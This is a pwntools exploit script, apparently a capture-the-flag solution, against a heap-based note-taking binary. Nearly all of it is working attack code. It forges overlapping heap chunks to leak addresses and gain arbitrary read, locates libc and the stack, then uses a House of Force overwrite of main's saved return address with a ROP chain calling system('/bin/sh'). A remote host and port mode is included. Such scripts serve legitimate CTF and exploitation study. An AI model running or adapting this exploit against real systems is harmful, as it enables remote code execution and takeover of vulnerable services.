#!/usr/bin/env python3
from pwn import *
import os, sys, glob

context.arch = 'amd64'
context.log_level = os.getenv('LOG', 'info')

BIN = './prob'

# Resolve files from either current working directory, the binary directory, or /mnt/data.
def first_existing(paths):
    for x in paths:
        if x and os.path.exists(x):
            return os.path.abspath(x)
    return None

def first_glob(patterns):
    for pat in patterns:
        g = sorted(glob.glob(pat))
        if g:
            return os.path.abspath(g[0])
    return None

# Accept both styles:
#   python3 solve.py ./prob
#   USE_LD=1 LD=./ld-linux-x86-64.so.2 LIBC=./libc.so.6 python3 solve.py ./prob
if len(sys.argv) >= 2 and not (len(sys.argv) == 3 and sys.argv[2].isdigit()):
    BIN = sys.argv[1]
BIN = os.path.abspath(BIN)
BIN_DIR = os.path.dirname(BIN)

LIBC_FILE = first_existing([
    os.getenv('LIBC', ''),
    os.path.join(BIN_DIR, 'libc.so.6'),
    os.path.join(os.getcwd(), 'libc.so.6'),
]) or first_glob([
    os.path.join(BIN_DIR, 'libc.so*'),
    os.path.join(os.getcwd(), 'libc.so*'),
    '/mnt/data/libc.so*',
])

LD_FILE = first_existing([
    os.getenv('LD', ''),
    os.path.join(BIN_DIR, 'ld-linux-x86-64.so.2'),
    os.path.join(os.getcwd(), 'ld-linux-x86-64.so.2'),
]) or first_glob([
    os.path.join(BIN_DIR, 'ld-linux-x86-64.so*'),
    os.path.join(os.getcwd(), 'ld-linux-x86-64.so*'),
    '/mnt/data/ld-linux-x86-64.so*',
])

elf = ELF(BIN, checksec=False)


def start():
    # local:   python3 solve_notebook_local_full.py ./prob
    # remote:  python3 solve_notebook_local_full.py HOST PORT
    if len(sys.argv) == 3 and sys.argv[2].isdigit():
        return remote(sys.argv[1], int(sys.argv[2]))
    # To force docker libc:
    #   USE_LD=1 LD=./ld-linux-x86-64.so.2 LIBC=./libc.so.6 python3 solve.py ./prob
    if os.getenv('USE_LD') == '1':
        if not LD_FILE:
            log.failure('USE_LD=1 but ld-linux file was not found. Set LD=./ld-linux-x86-64.so.2')
            raise SystemExit
        if not LIBC_FILE:
            log.failure('USE_LD=1 but libc file was not found. Set LIBC=./libc.so.6')
            raise SystemExit
        libdir = os.path.dirname(os.path.abspath(LIBC_FILE))
        return process([os.path.abspath(LD_FILE), '--library-path', libdir, BIN])
    return process(BIN)

p = start()
p.recvuntil(b'cmd > ')


def cmd(c):
    p.sendline(str(c).encode() if isinstance(c, int) else c)


def sla(x, y):
    p.sendlineafter(x, str(y).encode() if isinstance(y, int) else y)


def switch(i):
    cmd(0)
    sla(b'Book: ', i)
    p.recvuntil(b'cmd > ')


def write_note(slot, size, data):
    cmd(1)
    sla(b'slot: ', slot)
    sla(b'size: ', size)
    p.sendafter(b'data: ', data)
    p.recvuntil(b'cmd > ')


def erase(slot):
    cmd(3)
    sla(b'slot: ', slot)
    p.recvuntil(b'cmd > ')


def read_note(slot):
    cmd(2)
    sla(b'slot: ', slot)
    return p.recvuntil(b'\ncmd > ', drop=True)


def p64x(x):
    return p64(x & 0xffffffffffffffff)


def u64x(b):
    return u64(b[:8].ljust(8, b'\x00'))

# ---------- Cage overlap layout ----------
A_USZ = 0xf0       # block 0x100
B_USZ = 0x400      # block 0x410
C_USZ = 0xf0       # block 0x100
OVL_USZ = 0xa10    # user size; aligned block is 0xa20
BOOK1_OFF_IN_OVL = 0x610
TOP_OFF_IN_OVL   = 0x970
TOP_CURR_NORMAL  = 0x4000000 - 0xc90 + 1


def make_overlap():
    switch(0)
    write_note(0, A_USZ, b'A' * A_USZ)
    write_note(1, B_USZ, b'B' * B_USZ)
    write_note(2, C_USZ, b'C' * C_USZ)

    switch(1)
    write_note(0, 0x20, b'D0' * 0x10)
    write_note(1, 0x20, b'D1' * 0x10)

    switch(0)
    erase(0)
    erase(1)
    erase(2)

    # short read keeps most old book1 contents intact, so we leak book1->notes[0].data
    write_note(0, OVL_USZ, b'Z')
    leak = read_note(0)
    if len(leak) < BOOK1_OFF_IN_OVL + 16:
        log.failure(f'overlap leak too short: {len(leak)}')
        p.interactive()
        raise SystemExit

    d0_ptr = u64x(leak[BOOK1_OFF_IN_OVL + 8 : BOOK1_OFF_IN_OVL + 16])
    heap_base = d0_ptr - 0xc40
    curr_top = heap_base + 0xc90
    log.success(f'book1 note0 data = {hex(d0_ptr)}')
    log.success(f'Cage heap base   = {hex(heap_base)}')
    log.success(f'Cage current top = {hex(curr_top)}')
    return heap_base, curr_top

heap_base, curr_top = make_overlap()


def refill_overlap(book1_payload=b'', top_curr=TOP_CURR_NORMAL):
    buf = bytearray(b'P' * OVL_USZ)
    # book1 block header
    buf[0x600:0x608] = p64x(0x100)
    buf[0x608:0x610] = p64x(0x311)
    # forged book1 notes
    buf[BOOK1_OFF_IN_OVL:BOOK1_OFF_IN_OVL + len(book1_payload)] = book1_payload
    # real top chunk header
    buf[TOP_OFF_IN_OVL:TOP_OFF_IN_OVL + 8] = p64x(0x30)
    buf[TOP_OFF_IN_OVL + 8:TOP_OFF_IN_OVL + 16] = p64x(top_curr)

    switch(0)
    erase(0)
    write_note(0, OVL_USZ, bytes(buf))


def set_book1_slots(entries):
    # entries: [(addr, size), ...], slot order starts at 0
    payload = b''.join(p64x(size) + p64x(addr) for addr, size in entries)
    refill_overlap(payload)


def arb_read(addr, size):
    set_book1_slots([(addr, size)])
    switch(1)
    return read_note(0)

# ---------- resolve libc base ----------
def parse_proc_maps(pid):
    """Return {path: elf_load_base}. Handles paths containing spaces."""
    out = {}
    maps_path = f'/proc/{pid}/maps'
    try:
        with open(maps_path, 'r', encoding='utf-8', errors='replace') as f:
            for line in f:
                parts = line.rstrip('\n').split(maxsplit=5)
                if len(parts) < 6:
                    continue
                rng, perms, off_s, dev, inode, path = parts
                if not path.startswith('/'):
                    continue
                try:
                    start_addr = int(rng.split('-')[0], 16)
                    off = int(off_s, 16)
                except ValueError:
                    continue
                base = start_addr - off
                if path not in out or base < out[path]:
                    out[path] = base
    except FileNotFoundError:
        pass
    return out

libc_path = LIBC_FILE
libc_base = None
pie_base = None

if len(sys.argv) == 3 and sys.argv[2].isdigit():
    # Remote cannot use /proc maps. A later version should leak this from the target.
    if os.getenv('LIBC_BASE'):
        libc_base = int(os.getenv('LIBC_BASE'), 16)
    if not libc_path:
        log.failure('remote mode needs LIBC=/path/to/libc.so.6 for offsets')
        raise SystemExit
else:
    # p.libs() can fail/mis-key paths when launching through ld-linux and when paths contain spaces.
    # Manual /proc/<pid>/maps parsing is more reliable.
    maps = parse_proc_maps(p.pid)
    for path, base in maps.items():
        bname = os.path.basename(path)
        if 'libc.so' in bname:
            libc_base = base
            # Use the user-supplied libc for offsets if present; otherwise use mapped path.
            if not libc_path:
                libc_path = path
            log.info(f'maps libc: {hex(base)} {path}')
        if os.path.abspath(path) == BIN or os.path.basename(path) == os.path.basename(BIN):
            pie_base = base
    if pie_base is not None:
        log.info(f'maps PIE:  {hex(pie_base)} {BIN}')

if not libc_path:
    log.failure('Cannot find libc file. Put libc.so.6 beside prob, or set LIBC=./libc.so.6')
    raise SystemExit
libc = ELF(libc_path, checksec=False)
if libc_base is None:
    log.failure('Found libc file for offsets, but could not find runtime libc base in /proc maps.')
    log.info('Try direct run: python3 solve_notebook_local_full_v2.py ./prob')
    log.info('or force files: USE_LD=1 LD=./ld-linux-x86-64.so.2 LIBC=./libc.so.6 python3 solve_notebook_local_full_v2.py ./prob')
    p.interactive()
    raise SystemExit
libc.address = libc_base
log.success(f'libc @ {hex(libc.address)} ({libc_path})')

rop = ROP(libc)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0]
binsh = next(libc.search(b'/bin/sh\x00'))
system = libc.sym['system']
log.info(f'pop rdi={hex(pop_rdi)} ret={hex(ret)} system={hex(system)} binsh={hex(binsh)}')

# ---------- leak stack through environ, then find main saved RIP ----------
environ_addr = libc.sym.get('environ', None) or libc.sym['__environ']
envp = u64x(arb_read(environ_addr, 8))
log.success(f'environ value / stack near = {hex(envp)}')

# In this Ubuntu 24.04 style libc, main returns to __libc_init_first+0x8a.
# This is much more stable than guessing rbp.
main_ret_values = []
if '__libc_init_first' in libc.sym:
    main_ret_values.append(libc.sym['__libc_init_first'] + 0x8a)
if '__libc_start_main' in libc.sym:
    # fallback candidates for other glibc layouts
    for off in (0x80, 0x85, 0x8a, 0xf3, 0x13a):
        main_ret_values.append(libc.sym['__libc_start_main'] + off)
main_ret_values = list(dict.fromkeys(main_ret_values))
log.info('main-ret candidates: ' + ', '.join(hex(x) for x in main_ret_values))

saved_rip = None
# envp is near the top of stack. Saved RIP of main is below it.
# Read page-by-page to avoid EFAULT if we step below the current stack mapping.
for span in (0x20000, 0x80000, 0x200000, 0x800000):
    lo = envp - span
    hi = envp + 0x1000
    log.info(f'scanning stack [{hex(lo)}, {hex(hi)})')
    for page in range(lo & ~0xfff, hi, 0x1000):
        data = arb_read(page, 0x1000)
        if len(data) < 8:
            continue
        for off in range(0, len(data) - 7, 8):
            q = u64x(data[off:off+8])
            if q in main_ret_values:
                saved_rip = page + off
                break
        if saved_rip:
            break
    if saved_rip:
        break

if not saved_rip:
    log.failure('Could not find main saved RIP on stack. Try increasing scan span.')
    p.interactive()
    raise SystemExit
log.success(f'main saved RIP slot = {hex(saved_rip)}')

# ---------- House of Force from corrupted Cage top to saved RIP ----------
# Allocation payloads are 0x10-aligned, while saved RIP is usually 8 mod 0x10.
# So return a chunk at saved_rip-8 and write: fake_saved_rbp || ROP.
target_payload = saved_rip - 8
new_top_header = target_payload - 0x10
delta = (new_top_header - curr_top) & 0xffffffffffffffff
filler_user_size = delta - 0x10
if filler_user_size <= 0:
    log.failure(f'bad filler size: {hex(filler_user_size)}')
    raise SystemExit
log.success(f'House-of-Force target payload = {hex(target_payload)}')
log.info(f'filler user size = {hex(filler_user_size)}')

# Make top chunk huge.
refill_overlap(top_curr=0xffffffffffffffff)

# Move top to target_payload-0x10. Short read is enough; read() is not a loop.
switch(0)
write_note(1, filler_user_size, b'F')

payload = flat(
    0xdeadbeefdeadbeef,  # saved rbp consumed by leave; value does not matter
    ret,                # align stack for system on some libc builds
    pop_rdi,
    binsh,
    system,
)
write_note(2, len(payload), payload)

log.success('ROP written. Send menu command 6 to return from main.')
cmd(6)
p.interactive()
